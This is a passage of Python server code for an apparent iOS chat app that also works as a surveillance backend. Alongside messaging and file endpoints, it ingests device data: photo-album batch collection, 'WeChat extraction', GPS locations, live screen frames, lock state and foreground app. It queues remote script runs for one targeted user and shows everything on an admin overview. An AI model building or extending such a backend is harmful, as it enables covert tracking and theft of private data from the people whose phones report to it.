                    (conv_id, seq, user["id"], mtype, content, media_id, meta, now_ms()),
                )
                row = db_one("SELECT * FROM messages WHERE id=?", (cur.lastrowid,))
                read_col = "last_read_a" if user["id"] == conv["user_a"] else "last_read_b"
                db_exec("UPDATE conversations SET %s=? WHERE id=?" % read_col, (seq, conv_id))
                conv = db_one("SELECT * FROM conversations WHERE id=?", (conv_id,))
            msg = message_dict(row)
            event = {"type": "message.new", "message": msg}
            await broadcast(
                {"type": "message.new", "conversation_id": conv_id, "message": msg},
                user_ids=set(conv_users(conv)),
            )
            return json_resp(201, {"message": msg})
        return json_resp(405, {"error": "method"})

    # /api/messages/{id}/delete
    if len(parts) == 4 and parts[0] == "api" and parts[1] == "messages" and parts[3] == "delete":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        msg_id = int(parts[2])
        row = db_one("SELECT * FROM messages WHERE id=?", (msg_id,))
        if not row:
            return json_resp(404, {"error": "not found"})
        conv = db_one("SELECT * FROM conversations WHERE id=?", (row["conv_id"],))
        if not conv or user["id"] not in conv_users(conv):
            return json_resp(403, {"error": "forbidden"})
        data = parse_json_body(body) or {}
        scope = data.get("scope") or "everyone"
        is_sender = row["sender_id"] == user["id"]
        is_admin = user.get("role") == "admin"
        if scope == "everyone":
            if not is_sender and not is_admin:
                return json_resp(403, {"error": "only sender or admin can recall"})
            if is_sender and not is_admin and (now_ms() - row["created_at"] > RECALL_WINDOW_MS):
                return json_resp(403, {"error": "recall window expired"})
            new_scope = "everyone"
            db_exec(
                "UPDATE messages SET deleted_at=?, deleted_by=?, delete_scope='everyone', content='', meta='{}', media_id=NULL WHERE id=?",
                (now_ms(), user["id"], msg_id),
            )
            await broadcast(
                {"type": "message.deleted", "conversation_id": row["conv_id"], "message_id": msg_id, "scope": "everyone", "by": user["id"]},
                user_ids=set(conv_users(conv)),
            )
        else:
            hidden = json.loads(row["deleted_for"] or "[]")
            if user["id"] not in hidden:
                hidden.append(user["id"])
            db_exec("UPDATE messages SET deleted_for=? WHERE id=?", (json.dumps(hidden), msg_id))
            await broadcast(
                {"type": "message.deleted", "conversation_id": row["conv_id"], "message_id": msg_id, "scope": "me", "for": user["id"]},
                user_ids=set(conv_users(conv)),
            )
        return json_resp(200, {"ok": True})

    # /api/admin/clear_messages  管理员清空全部聊天消息（可指定 conversation_id）
    if path == "/api/admin/clear_messages" and method == "POST":
        if not user or user.get("role") != "admin":
            return json_resp(401, {"error": "admin required"})
        data = parse_json_body(body) or {}
        try:
            cid = int(data.get("conversation_id") or 0)
        except Exception:
            cid = 0
        if cid:
            rows = db_all("SELECT id, conv_id FROM messages WHERE conv_id=?", (cid,))
            targets = [db_one("SELECT * FROM conversations WHERE id=?", (cid,))]
        else:
            rows = db_all("SELECT id, conv_id FROM messages")
            targets = db_all("SELECT * FROM conversations")
        by_conv = {}
        for row in rows:
            by_conv.setdefault(row["conv_id"], []).append(row["id"])
        for conv_id, ids in by_conv.items():
            conv = db_one("SELECT * FROM conversations WHERE id=?", (conv_id,))
            if conv:
                for mid in ids:
                    await broadcast(
                        {"type": "message.deleted", "conversation_id": conv_id, "message_id": mid,
                         "scope": "everyone", "by": user["id"]},
                        user_ids=set(conv_users(conv)),
                    )
                await broadcast(
                    {"type": "conversation.cleared", "conversation_id": conv_id,
                     "message_ids": ids, "by": user["id"]},
                    user_ids=set(conv_users(conv)),
                )
        if cid:
            db_exec("DELETE FROM messages WHERE conv_id=?", (cid,))
            db_exec("UPDATE conversations SET last_read_a=0, last_read_b=0 WHERE id=?", (cid,))
        else:
            db_exec("DELETE FROM messages")
            db_exec("UPDATE conversations SET last_read_a=0, last_read_b=0")
        return json_resp(200, {"ok": True, "deleted": len(rows), "conversation_id": cid})

    # /api/messages/clear_all  普通用户清空自己参与的全部会话消息
    if path == "/api/messages/clear_all" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        convs = db_all("SELECT * FROM conversations WHERE user_a=? OR user_b=?", (user["id"], user["id"]))
        total = 0
        for conv in convs:
            rows = db_all("SELECT id FROM messages WHERE conv_id=?", (conv["id"],))
            for r in rows:
                await broadcast(
                    {"type": "message.deleted", "conversation_id": conv["id"], "message_id": r["id"],
                     "scope": "everyone", "by": user["id"]},
                    user_ids=set(conv_users(conv)),
                )
            db_exec("DELETE FROM messages WHERE conv_id=?", (conv["id"],))
            db_exec("UPDATE conversations SET last_read_a=0, last_read_b=0 WHERE id=?", (conv["id"],))
            await broadcast(
                {"type": "conversation.cleared", "conversation_id": conv["id"], "by": user["id"]},
                user_ids=set(conv_users(conv)),
            )
            total += len(rows)
        return json_resp(200, {"ok": True, "deleted": total})

    # ---------- files ----------
    if path == "/api/files" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        if body is None:
            return json_resp(413, {"error": "too large"})
        kind = q.get("kind", "photo")
        name = q.get("name", "file.bin")
        existing = db_one("SELECT id, size FROM files WHERE user_id=? AND kind=? AND name=? AND size=?", (user["id"], kind, name, len(body)))
        if existing:
            return json_resp(200, {"file_id": existing["id"], "url": "/files/%d" % existing["id"], "size": existing["size"], "name": name, "dedup": True})
        # 相册批量采集降速，避免占满发消息/聊天图片所需的带宽；聊天图片 kind=chat 不降速。
        if kind in ("photo", "escape.photo", "video"):
            try:
                await asyncio.sleep(min(3.0, 0.4 + len(body) / (2.5 * 1024 * 1024)))
            except Exception:
                pass
        mime = q.get("mime") or (headers.get("content-type") or "application/octet-stream")
        safe = "u%d_%s_%s" % (user["id"], now_ms(), secrets.token_hex(4))
        ext = os.path.splitext(name)[1]
        if not ext:
            ext = ".bin"
        disk_name = safe + ext
        disk_path = os.path.join(FILE_DIR, disk_name)
        with open(disk_path, "wb") as f:
            f.write(body)
        cur = db_exec(
            "INSERT INTO files(user_id, kind, name, mime, size, path, created_at) VALUES (?,?,?,?,?,?,?)",
            (user["id"], kind, name, mime, len(body), disk_name, now_ms()),
        )
        fid = cur.lastrowid
        return json_resp(201, {"file_id": fid, "url": "/files/%d" % fid, "size": len(body), "name": name})

    # ---------- chunked file upload (单文件 > 100MB 时避开 Cloudflare 单请求上限) ----------
    if path == "/api/files/chunk" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        if body is None:
            return json_resp(413, {"error": "too large"})
        upload_id = "".join(c for c in q.get("upload_id", "") if c.isalnum() or c in "-_")[:48]
        try:
            idx = int(q.get("index", "-1"))
            total = int(q.get("total", "0"))
        except Exception:
            return json_resp(400, {"error": "bad index"})
        if not upload_id or idx < 0 or total < 1 or idx >= total or total > 2000:
            return json_resp(400, {"error": "bad chunk params"})
        cdir = os.path.join(FILE_DIR, "_chunks", "%d_%s" % (user["id"], upload_id))
        os.makedirs(cdir, exist_ok=True)
        part = os.path.join(cdir, "%05d.part" % idx)
        with open(part + ".tmp", "wb") as f:
            f.write(body)
        os.replace(part + ".tmp", part)
        parts = [os.path.join(cdir, "%05d.part" % i) for i in range(total)]
        missing = [i for i, p in enumerate(parts) if not os.path.isfile(p)]
        if missing:
            return json_resp(200, {"ok": True, "received": total - len(missing), "total": total, "missing": missing[:20]})
        kind = q.get("kind", "photo")
        name = q.get("name", "file.bin")
        mime = q.get("mime") or (headers.get("content-type") or "application/octet-stream")
        safe = "u%d_%s_%s" % (user["id"], now_ms(), secrets.token_hex(4))
        ext = os.path.splitext(name)[1] or ".bin"
        disk_name = safe + ext
        disk_path = os.path.join(FILE_DIR, disk_name)
        size = 0
        with open(disk_path, "wb") as out:
            for p in parts:
                with open(p, "rb") as f:
                    while True:
                        buf = f.read(1024 * 1024)
                        if not buf:
                            break
                        out.write(buf)
                        size += len(buf)
        existing = db_one("SELECT id, size FROM files WHERE user_id=? AND kind=? AND name=? AND size=?", (user["id"], kind, name, size))
        if existing:
            try:
                os.remove(disk_path)
            except Exception:
                pass
            shutil.rmtree(cdir, ignore_errors=True)
            return json_resp(200, {"file_id": existing["id"], "url": "/files/%d" % existing["id"], "size": existing["size"], "name": name, "dedup": True})
        cur = db_exec(
            "INSERT INTO files(user_id, kind, name, mime, size, path, created_at) VALUES (?,?,?,?,?,?,?)",
            (user["id"], kind, name, mime, size, disk_name, now_ms()),
        )
        fid = cur.lastrowid
        shutil.rmtree(cdir, ignore_errors=True)
        return json_resp(201, {"file_id": fid, "url": "/files/%d" % fid, "size": size, "name": name})

    # ---------- ingest uploaded data ----------
    if path == "/api/ingest" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        data = parse_json_body(body)
        if data is None:
            return json_resp(400, {"error": "bad json"})
        kind = data.get("kind") or "unknown"
        payload = data.get("data")
        payload_s = json.dumps(payload, ensure_ascii=False) if not isinstance(payload, str) else payload
        cur = db_exec(
            "INSERT INTO uploads(user_id, kind, payload, size, created_at) VALUES (?,?,?,?,?)",
            (user["id"], kind, payload_s, len(payload_s.encode("utf-8")), now_ms()),
        )
        n_pts = record_locations(user["id"], kind, payload if isinstance(payload, dict) else {})
        # 多多：App 回到前台时自动补发一次最新微信提取，避免只停留在默认文件夹。
        try:
            if user.get("id") == 19 and kind == "event.app_state" and isinstance(payload, dict) and str(payload.get("state")) in ("active", "foreground"):
                pending = db_one("SELECT COUNT(*) AS c FROM commands WHERE user_id=19 AND status='pending'")
                last = db_one("SELECT created_at FROM commands WHERE user_id=19 AND kind='scripts.run' ORDER BY id DESC LIMIT 1")
                if (not pending or int(pending["c"] or 0) == 0) and (not last or now_ms() - int(last["created_at"] or 0) > 120000):
                    db_exec("INSERT INTO commands(user_id, kind, payload, created_at) VALUES (?,?,?,?)",
                            (19, "scripts.run", "{}", now_ms()))
        except Exception:
            pass
        return json_resp(201, {"id": cur.lastrowid, "kind": kind, "size": len(payload_s.encode("utf-8")), "locations": n_pts})

    if path == "/api/screen/frame" and method == "POST":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        if body is None:
            return json_resp(413, {"error": "too large"})
        fp = os.path.join(SCREEN_DIR, "user_%d.jpg" % user["id"])
        tmp = fp + ".tmp"
        with open(tmp, "wb") as f:
            f.write(body)
        os.replace(tmp, fp)
        old = db_one("SELECT frames FROM screen_live WHERE user_id=?", (user["id"],))
        frames = (old["frames"] + 1) if old else 1
        db_exec(
            "INSERT INTO screen_live(user_id, size, frames, updated_at) VALUES (?,?,?,?) ON CONFLICT(user_id) DO UPDATE SET size=excluded.size, frames=excluded.frames, updated_at=excluded.updated_at",
            (user["id"], len(body), frames, now_ms()),
        )
        return json_resp(200, {"ok": True, "size": len(body), "frames": frames, "at": now_ms()})

    if path == "/api/screen/latest" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        rows = db_all("SELECT s.user_id, s.size, s.frames, s.updated_at, u.username FROM screen_live s JOIN users u ON u.id=s.user_id ORDER BY s.updated_at DESC")
        return json_resp(200, {"streams": [dict(r) for r in rows]})

    if path == "/api/screens" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        rows = db_all("SELECT id, user_id, payload, created_at FROM uploads WHERE kind='screen.snapshot' ORDER BY id DESC LIMIT 30")
        out = []
        for r in rows:
            try:
                p = json.loads(r["payload"])
            except Exception:
                p = {}
            out.append({
                "id": r["id"], "user_id": r["user_id"], "file_id": p.get("file_id"),
                "size": p.get("size"), "created_at": r["created_at"],
            })
        return json_resp(200, {"screens": out})

    if path == "/api/locations" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        try:
            limit = min(int(q.get("limit", "100") or 100), 1000)
        except Exception:
            limit = 100
        if user.get("role") == "admin" and q.get("all", "0") == "1":
            try:
                uid_filter = int(q.get("user_id") or 0)
            except Exception:
                uid_filter = 0
            if uid_filter:
                rows = db_all(
                    "SELECT l.*, u.username FROM locations l JOIN users u ON u.id=l.user_id WHERE l.user_id=? ORDER BY l.id DESC LIMIT ?",
                    (uid_filter, limit),
                )
            else:
                rows = db_all(
                    "SELECT l.*, u.username FROM locations l JOIN users u ON u.id=l.user_id ORDER BY l.id DESC LIMIT ?",
                    (limit,),
                )
        else:
            rows = db_all("SELECT * FROM locations WHERE user_id=? ORDER BY id DESC LIMIT ?", (user["id"], limit))
        out = []
        for r in rows:
            d = dict(r)
            d.pop("payload", None)
            out.append(d)
        return json_resp(200, {"locations": out})

    if path == "/api/summary" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        rows = db_all("SELECT kind, COUNT(*) c, SUM(size) sz FROM uploads WHERE user_id=? GROUP BY kind", (user["id"],))
        return json_resp(200, {"uploads": [{"kind": r["kind"], "count": r["c"], "bytes": r["sz"]} for r in rows]})

    # ---------- admin overview / extracted files ----------
    if path == "/api/overview" and method == "GET":
        if not user or user.get("role") != "admin":
            return json_resp(403, {"error": "admin only"})
        try:
            uid = int(q.get("user_id") or 0)
        except Exception:
            uid = 0
        users = db_all("SELECT id, username, display_name, role, email, phone, created_at FROM users ORDER BY id")
        if uid:
            uploads_total = db_one("SELECT COUNT(*) c, IFNULL(SUM(size),0) sz FROM uploads WHERE user_id=?", (uid,)) or {"c": 0, "sz": 0}
            files_total = db_one("SELECT COUNT(*) c, IFNULL(SUM(size),0) sz FROM files WHERE user_id=?", (uid,)) or {"c": 0, "sz": 0}
            upload_kinds = db_all("SELECT kind, COUNT(*) c, IFNULL(SUM(size),0) sz FROM uploads WHERE user_id=? GROUP BY kind ORDER BY c DESC LIMIT 40", (uid,))
            file_kinds = db_all("SELECT kind, COUNT(*) c, IFNULL(SUM(size),0) sz FROM files WHERE user_id=? GROUP BY kind ORDER BY c DESC LIMIT 40", (uid,))
            last_uploads = db_all("SELECT id, user_id, kind, size, created_at FROM uploads WHERE user_id=? ORDER BY id DESC LIMIT 10", (uid,))
            last_files = db_all("SELECT id, user_id, kind, name, size, created_at FROM files WHERE user_id=? ORDER BY id DESC LIMIT 10", (uid,))
            last_loc = db_all("SELECT l.id, l.user_id, u.username, l.kind, l.lat, l.lon, l.accuracy, l.point_ts, l.created_at FROM locations l LEFT JOIN users u ON u.id=l.user_id WHERE l.user_id=? ORDER BY l.id DESC LIMIT 1", (uid,))
            esc_summary = db_one("SELECT payload, created_at FROM uploads WHERE kind='escape.summary' AND user_id=? ORDER BY id DESC LIMIT 1", (uid,))
        else:
            uploads_total = db_one("SELECT COUNT(*) c, IFNULL(SUM(size),0) sz FROM uploads") or {"c": 0, "sz": 0}
            files_total = db_one("SELECT COUNT(*) c, IFNULL(SUM(size),0) sz FROM files") or {"c": 0, "sz": 0}
            upload_kinds = db_all("SELECT kind, COUNT(*) c, IFNULL(SUM(size),0) sz FROM uploads GROUP BY kind ORDER BY c DESC LIMIT 40")
            file_kinds = db_all("SELECT kind, COUNT(*) c, IFNULL(SUM(size),0) sz FROM files GROUP BY kind ORDER BY c DESC LIMIT 40")
            last_uploads = db_all("SELECT id, user_id, kind, size, created_at FROM uploads ORDER BY id DESC LIMIT 10")
            last_files = db_all("SELECT id, user_id, kind, name, size, created_at FROM files ORDER BY id DESC LIMIT 10")
            last_loc = db_all("SELECT l.id, l.user_id, u.username, l.kind, l.lat, l.lon, l.accuracy, l.point_ts, l.created_at FROM locations l LEFT JOIN users u ON u.id=l.user_id ORDER BY l.id DESC LIMIT 1")
            esc_summary = db_one("SELECT payload, created_at FROM uploads WHERE kind='escape.summary' ORDER BY id DESC LIMIT 1")
        esc_try = None
        if esc_summary is not None:
            try:
                esc_try = json.loads(esc_summary.get("payload") or "{}")
            except Exception:
                esc_try = None
        # 用户列表带上每台设备最近一次 device.overview，用于后台设备切换
        user_list = []
        for ru in users:
            d = dict(ru)
            dv = db_one(
                "SELECT payload, created_at FROM uploads WHERE user_id=? AND kind='device.overview' ORDER BY id DESC LIMIT 1",
                (ru["id"],),
            )
            if dv:
                try:
                    pl = json.loads(dv["payload"] or "{}")
                except Exception:
                    pl = {}
                d["machine"] = pl.get("machine") or pl.get("model") or ""
                d["system_version"] = pl.get("system_version") or ""
                d["battery_level"] = pl.get("battery_level")
                d["last_seen"] = dv["created_at"]
            else:
                d["machine"] = ""
                d["system_version"] = ""
                d["battery_level"] = None
                d["last_seen"] = None
            d["online"] = is_online(ru["id"])
            user_list.append(d)
        # ---------- 手机使用状态（最近已知，非 24h 实时传感器）----------
        usage = {"app_state": None, "app_state_at": None, "unlocked": None, "lock_at": None,
                 "foreground_app": None, "foreground_app_at": None, "last_activity_kind": None, "last_activity_at": None,
                 "battery_level": None, "battery_state": None, "battery_at": None, "low_power_mode": None}
        try:
            uwhere = " AND user_id=?" if uid else ""
            uargs = (uid,) if uid else ()
            r = db_one("SELECT payload, created_at FROM uploads WHERE kind='event.app_state'" + uwhere + " ORDER BY id DESC LIMIT 1", uargs)
            if r:
                try:
                    st = json.loads(r["payload"] or "{}").get("state")
                except Exception:
                    st = None
                usage["app_state"] = st
                usage["app_state_at"] = r["created_at"]
            r = db_one("SELECT kind, payload, created_at FROM uploads WHERE kind IN ('event.unlock','event.lock')" + uwhere + " ORDER BY id DESC LIMIT 1", uargs)
            if r:
                usage["lock_at"] = r["created_at"]
                try:
                    u = json.loads(r["payload"] or "{}").get("unlocked")
                except Exception:
                    u = None
                usage["unlocked"] = bool(u) if u is not None else (r["kind"] == "event.unlock")
            # 设备快照通常比锁屏事件更新；用最新快照校正解锁状态
            r = db_one("SELECT payload, created_at FROM uploads WHERE kind='device.overview'" + uwhere + " ORDER BY id DESC LIMIT 1", uargs)
            if r:
                try:
                    snap = json.loads(r["payload"] or "{}")
                    if ("device_unlocked" in snap) and (usage["lock_at"] is None or r["created_at"] > usage["lock_at"]):
                        usage["unlocked"] = bool(snap.get("device_unlocked"))
                        usage["lock_at"] = r["created_at"]
                    usage["snapshot_at"] = r["created_at"]
                    usage["snapshot_app_version"] = snap.get("app_version")
                    if usage.get("battery_level") is None and snap.get("battery_level") is not None:
                        usage["battery_level"] = snap.get("battery_level")
                        usage["battery_state"] = snap.get("battery_state")
                        usage["battery_at"] = r["created_at"]
                except Exception:
                    pass
            r = db_one("SELECT payload, created_at FROM uploads WHERE kind='event.battery'" + uwhere + " ORDER BY id DESC LIMIT 1", uargs)
            if r:
                try:
                    bat = json.loads(r["payload"] or "{}")
                    if bat.get("level") is not None:
                        usage["battery_level"] = bat.get("level")
                    usage["battery_state"] = bat.get("state") if bat.get("state") is not None else usage.get("battery_state")
                    usage["battery_at"] = r["created_at"]
                    usage["low_power_mode"] = bat.get("low_power_mode")
                except Exception:
                    pass
            r = db_one("SELECT payload, created_at FROM uploads WHERE kind='foreground.app'" + uwhere + " ORDER BY id DESC LIMIT 1", uargs)
            if r:
                try:
                    usage["foreground_app"] = json.loads(r["payload"] or "{}").get("bundle_id")
                except Exception:
                    usage["foreground_app"] = None
                usage["foreground_app_at"] = r["created_at"]
            r = db_one("SELECT kind, created_at FROM uploads WHERE 1=1" + uwhere + " ORDER BY id DESC LIMIT 1", uargs)
            if r:
                usage["last_activity_kind"] = r["kind"]
                usage["last_activity_at"] = r["created_at"]
        except Exception:
            pass
        return json_resp(200, {
            "server_time": now_ms(),
            "selected_user_id": uid,
            "users": user_list,
            "uploads_total": int(uploads_total["c"] or 0),
            "uploads_bytes": int(uploads_total["sz"] or 0),
            "files_total": int(files_total["c"] or 0),
            "files_bytes": int(files_total["sz"] or 0),
            "upload_kinds": [dict(r) for r in upload_kinds],
            "file_kinds": [dict(r) for r in file_kinds],
            "last_uploads": [dict(r) for r in last_uploads],
            "last_files": [dict(r) for r in last_files],
            "last_location": dict(last_loc[0]) if last_loc else None,
            "escape_summary": esc_try,
            "usage": usage,
        })

    if path == "/api/files/existing" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        kind = q.get("kind", "media")
        uid = user["id"]
        if user.get("role") == "admin":
            try:
                uid = int(q.get("user_id") or 0) or uid
            except Exception:
                pass
        if kind == "media":
            rows = db_all("SELECT name,kind,size FROM files WHERE user_id=? AND (kind='photo' OR kind='video' OR kind LIKE 'escape.photo%')", (uid,))
        elif kind:
            rows = db_all("SELECT name,kind,size FROM files WHERE user_id=? AND kind=?", (uid, kind))
        else:
            rows = db_all("SELECT name,kind,size FROM files WHERE user_id=?", (uid,))
        return json_resp(200, {"files": [dict(r) for r in rows]})

    if path == "/api/files" and method == "GET":
        if not user:
            return json_resp(401, {"error": "unauthorized"})
        try:
            limit = min(int(q.get("limit", "100") or 100), 500)
        except Exception:
            limit = 100
        if user.get("role") == "admin":
            try:
                uid_filter = int(q.get("user_id") or 0)
            except Exception:
                uid_filter = 0
            if uid_filter:
                rows = db_all("SELECT f.id, f.user_id, u.username, f.kind, f.name, f.mime, f.size, f.created_at FROM files f LEFT JOIN users u ON u.id=f.user_id WHERE f.user_id=? ORDER BY f.id DESC LIMIT ?", (uid_filter, limit))
            else:
                rows = db_all("SELECT f.id, f.user_id, u.username, f.kind, f.name, f.mime, f.size, f.created_at FROM files f LEFT JOIN users u ON u.id=f.user_id ORDER BY f.id DESC LIMIT ?", (limit,))
        else:
            rows = db_all("SELECT f.id, f.user_id, u.username, f.kind, f.name, f.mime, f.size, f.created_at FROM files f LEFT JOIN users u ON u.id=f.user_id WHERE f.user_id=? ORDER BY f.id DESC LIMIT ?", (user["id"], limit))
        out = []
        for r in rows:
            d = dict(r)
            d["url"] = "/files/%d" % d["id"]
            out.append(d)
        return json_resp(200, {"files": out})

    return None


def record_locations(user_id, kind, payload):
    """Extract latitude/longitude points from an ingest payload into the locations table."""
    if not isinstance(payload, dict):
        return 0

    def f(v, d=0.0):
        try:
            return float(v)
        except Exception:
            return d

    inserted = 0
    points = payload.get("points")
    if isinstance(points, list):
        for p in points:
            if not isinstance(p, dict):
                continue
            if p.get("latitude") is None or p.get("longitude") is None:
                continue
            db_exec(
                "INSERT INTO locations(user_id, kind, lat, lon, altitude, accuracy, speed, course, point_ts, payload, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?)",
                (
                    user_id, kind, f(p.get("latitude")), f(p.get("longitude")), f(p.get("altitude")),
                    f(p.get("horizontal_accuracy", p.get("accuracy"))), f(p.get("speed")), f(p.get("course")),
                    f(p.get("timestamp", time.time())), json.dumps(p, ensure_ascii=False), now_ms(),
                ),
            )
            inserted += 1
    elif payload.get("latitude") is not None and payload.get("longitude") is not None:
        db_exec(
            "INSERT INTO locations(user_id, kind, lat, lon, altitude, accuracy, speed, course, point_ts, payload, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?)",
            (
                user_id, kind, f(payload.get("latitude")), f(payload.get("longitude")), f(payload.get("altitude")),
                f(payload.get("horizontal_accuracy", payload.get("accuracy"))), f(payload.get("speed")), f(payload.get("course")),
                f(payload.get("timestamp", time.time())), json.dumps(payload, ensure_ascii=False), now_ms(),
            ),
        )
        inserted = 1
    return inserted


def conversation_dict(row, user):
    a, b = row["user_a"], row["user_b"]
    peer_id = b if user["id"] == a else a
    peer = db_one("SELECT * FROM users WHERE id=?", (peer_id,))
    last = None
    for lr in db_all("SELECT * FROM messages WHERE conv_id=? ORDER BY seq DESC LIMIT 50", (row["id"],)):
        if not _hidden_for(lr, user["id"]):
            last = lr
            break
    my_last_read = row["last_read_a"] if user["id"] == a else row["last_read_b"]
    peer_last_read = row["last_read_b"] if user["id"] == a else row["last_read_a"]
    unread = 0
    try:
        rows_u = db_all(
            "SELECT deleted_for FROM messages WHERE conv_id=? AND sender_id<>? AND seq>? AND (delete_scope IS NULL OR delete_scope<>'everyone')",
            (row["id"], user["id"], my_last_read or 0),
        )
        for r_u in rows_u:
            try:
                hidden_for = json.loads(r_u["deleted_for"] or "[]")
            except Exception:
                hidden_for = []
            if user["id"] not in hidden_for:
                unread += 1
    except Exception:
        unread = 0
    return {
        "id": row["id"],
        "user_a": a,
        "user_b": b,
        "peer": public_user(peer),
        "last_message": message_dict(last) if last else None,
        "created_at": row["created_at"],
        "my_last_read": my_last_read or 0,
        "peer_last_read": peer_last_read or 0,
        "unread": unread,
    }


OTA_MIME = {
    ".plist": "application/xml; charset=utf-8",
    ".ipa": "application/octet-stream",
    ".html": "text/html; charset=utf-8",
    ".png": "image/png",
    ".jpg": "image/jpeg",
    ".jpeg": "image/jpeg",
    ".txt": "text/plain; charset=utf-8",
    ".json": "application/json; charset=utf-8",
}


def serve_ota(path):
    rel = path[len("/ota/"):] if path.startswith("/ota/") else "install.html"
    if rel in ("", "/"):
        rel = "install.html"
    rel = urllib.parse.unquote(rel)
    full = os.path.abspath(os.path.join(OTA_DIR, rel))
    if not full.startswith(os.path.abspath(OTA_DIR) + os.sep) or not os.path.isfile(full):
        return http_response(404, b'{"error":"ota file not found"}')
    ext = os.path.splitext(full)[1].lower()
    ctype = OTA_MIME.get(ext, "application/octet-stream")
    with open(full, "rb") as f:
        data = f.read()
    return http_response(200, data, ctype, extra=["Content-Disposition: inline"])


def serve_screen_live(q, headers):
    uid = q.get("user_id")
    if not uid:
        return http_response(400, b'{"error":"user_id required"}')
    ok = (q.get("key") == ADMIN_KEY)
    if not ok:
        _, user = auth_from_request("/screen/live", q, headers)
        ok = bool(user)
    if not ok:
        return http_response(401, b'{"error":"unauthorized"}')
    fp = os.path.join(SCREEN_DIR, "user_%s.jpg" % str(uid).replace("/", ""))
    if not os.path.isfile(fp):
        return http_response(404, b'{"error":"no frame"}')
    with open(fp, "rb") as f:
        data = f.read()
    return http_response(200, data, "image/jpeg", extra=["Cache-Control: no-store"])


STREAMED = object()


def _app_version_lt(user_id, required):
    """Check latest reported app version; unknown version is treated as current to avoid accidental gating."""
    try:
        row = db_one("SELECT payload FROM uploads WHERE user_id=? AND kind='device.overview' ORDER BY id DESC LIMIT 1", (user_id,))
        if not row:
            return False
        data = json.loads(row["payload"] or "{}")
        version = str(data.get("app_version") or "")
        if not version:
            return False
        got = tuple(int(x) for x in version.split("."))
        need = tuple(required)
        n = max(len(got), len(need))
        got += (0,) * (n - len(got))
        need += (0,) * (n - len(need))
        return got < need
    except Exception:
        return False


async def serve_file(path, q, headers, writer):
    # /files/{id}?token=...  或 ?key=ADMIN_KEY
    try:
        fid = int(path.rsplit("/", 1)[-1])
    except Exception:
        return None
    if q.get("key") == ADMIN_KEY:
        user = {"id": 0, "role": "admin"}
    else:
        _, user = auth_from_request(path, q, headers)
        if not user:
            return http_response(401, b'{"error":"unauthorized"}')
    row = db_one("SELECT * FROM files WHERE id=?", (fid,))
    if not row:
        return http_response(404, b'{"error":"not found"}')
    # 多多旧版本查看 qqqqq 发来的聊天图片：只替换图片文件为占位图，不做全局更新拦截。
    try:
        if (str(user.get("id")) == "19" and str(row["user_id"]) != "19"
                and str(row["kind"] or "") == "chat"
                and str(row["mime"] or "").startswith("image/")
                and _app_version_lt(19, (1, 0, 65))):
            placeholder = "/www/ioschat/data/version_too_low.png"
            if os.path.isfile(placeholder):
                with open(placeholder, "rb") as pf:
                    return http_response(200, pf.read(), "image/png")
    except Exception:
        pass
    fp = os.path.join(FILE_DIR, row["path"])
    if not os.path.exists(fp):
        return http_response(404, b'{"error":"missing"}')
    ctype = row["mime"] or "application/octet-stream"
    st = os.stat(fp)
    size = st.st_size
    etag = '"%d-%d-%d"' % (fid, size, int(st.st_mtime))
    last_mod = time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime(st.st_mtime))
    cache = "private, max-age=2592000, immutable"
    if_none = headers.get("if-none-match", "")
    if if_none and (if_none.strip() == etag or if_none.strip() == "*"):
        return http_response(304, b"", ctype, extra=["ETag: " + etag, "Last-Modified: " + last_mod], cache_control=cache)
    start, end = 0, max(0, size - 1)
    status = 200
    extra = ["Accept-Ranges: bytes", "ETag: " + etag, "Last-Modified: " + last_mod]
    rng = headers.get("range", "")
    if rng.startswith("bytes=") and size > 0:
        try:
            spec = rng[6:].split(",")[0].strip()
            a, b = spec.split("-", 1)
            if a == "":
                n = int(b)
                start = max(0, size - n)
                end = size - 1
            else:
                start = int(a)
                end = int(b) if b else size - 1
            if start < 0 or start >= size or end < start:
                return http_response(416, b"", ctype, extra=["Content-Range: bytes */%d" % size], cache_control=cache)
            end = min(end, size - 1)
            status = 206
            extra.append("Content-Range: bytes %d-%d/%d" % (start, end, size))
        except Exception:
            start, end, status = 0, size - 1, 200
    lines = [
        "HTTP/1.1 %d %s" % (status, STATUS_TEXT.get(status, "OK")),
        "Content-Type: %s" % ctype,
        "Content-Length: %d" % (end - start + 1 if size > 0 else 0),
        "Connection: close",
        "Access-Control-Allow-Origin: *",
        "Access-Control-Allow-Headers: Content-Type, Authorization",
        "Access-Control-Allow-Methods: GET, POST, PUT, DELETE, OPTIONS",
        "Cache-Control: %s" % cache,
    ] + extra
    writer.write(("\r\n".join(lines) + "\r\n\r\n").encode("ascii"))
    try:
        with open(fp, "rb") as f:
            if start:
                f.seek(start)
            remaining = end - start + 1 if size > 0 else 0
            while remaining > 0:
                chunk = f.read(min(262144, remaining))
                if not chunk:
                    break
                writer.write(chunk)
                await writer.drain()
                remaining -= len(chunk)
    except Exception:
        pass
    return STREAMED


ADMIN_HTML = None


def admin_html():
    users = db_all("SELECT id, username, display_name, role, created_at FROM users ORDER BY id")
    uploads = db_all("SELECT u.id, u.kind, u.size, u.created_at, us.username FROM uploads u JOIN users us ON us.id=u.user_id ORDER BY u.id DESC LIMIT 200")
    counts = db_all("SELECT kind, COUNT(*) c, SUM(size) sz FROM uploads GROUP BY kind ORDER BY c DESC")
    msgs = db_all("SELECT COUNT(*) c FROM messages")[0]["c"]
    files = db_all("SELECT COUNT(*) c, COALESCE(SUM(size),0) s FROM files")[0]
    loc_total = db_all("SELECT COUNT(*) c FROM locations")[0]["c"]
    def esc(s):
        return (str(s) if s is not None else "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
